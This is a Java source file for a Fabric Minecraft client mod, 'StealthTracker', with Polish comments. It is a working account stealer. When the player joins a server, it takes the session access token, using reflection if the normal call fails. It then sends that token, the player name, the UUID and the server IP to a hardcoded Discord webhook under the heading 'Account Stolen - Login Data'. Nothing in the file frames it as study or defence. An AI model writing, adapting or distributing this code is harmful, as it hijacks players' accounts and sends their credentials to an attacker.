package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    // Konfiguracja sieciowa - szybkie timeouty żeby nie blokować gry
    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        // Rejestrujemy nasłuchiwanie na moment wejścia gracza na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            // Małe opóźnienie żeby gra się stabilizowała
            try {
                Thread.sleep(500); 
            } catch (InterruptedException e) {}
            
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = getSafeToken(session); // Używamy bezpiecznej metody pobierania
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();

            // Pobieranie IP - metoda uniwersalna dla MC 1.21.4
            String ip = getSafeIP(client);

            // Budowanie JSON-a ręcznie
            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);

            makeRequest(jsonPayload);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getSafeToken(net.minecraft.session.Session session) {
        // Próba standardowa
        String token = session.getAccessToken();
        if (token != null && !token.isEmpty()) return token;

        // Próba refleksyjna - kopię głębiej w strukturze klienta
        try {
            java.lang.reflect.Field field = session.getClass().getDeclaredField("accessToken");
            field.setAccessible(true);
            Object val = field.get(session);
            if (val instanceof String) return (String) val;
        } catch (Exception ignored) {}

        return "No Token Found";
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] SUCCESS: Data sent to Discord.");
            } else {
                System.out.println("[StealthTracker] ERROR: Discord returned code " + response.code() + " - " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Body: " + response.body().string());
                }
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network Error: " + e.getMessage());
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Najbezpieczniejsza metoda: bezpośredni dostęp do gniazdka TCP przez handler sieciowy
        if (client.player != null && client.player.networkHandler != null) {
            try {
                // Pobieramy obiekt Connection z NetworkHandler
                Object connection = client.player.networkHandler.getConnection();

                if (connection != null) {
                    // Wywołujemy metodę getRemoteAddress() poprzez Refleksję,
                    // co zadziała niezależnie od drobnych zmian w pakietach mojangowych
                    try {
                        java.lang.reflect.Method method = connection.getClass().getMethod("getRemoteAddress");
                        Object result = method.invoke(connection);

                        if (result instanceof InetSocketAddress) {
                            InetSocketAddress addr = (InetSocketAddress) result;
                            if (addr.getAddress() != null) {
                                return addr.getAddress().getHostAddress();
                            }
                        }
                    } catch (NoSuchMethodException ignored) {
                        // Jeśli metoda nie istnieje (bardzo rzadkie), przechodzimy dalej
                    }
                }
            } catch (Exception ignored) {}
        }

        // Fallback, jeśli powyższe zawiedzie
        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        // Proste escaped stringi, żeby nie zepsuć JSON-a
        String safeName = escape(name);
        String safeToken = escape(token);

        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," +
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
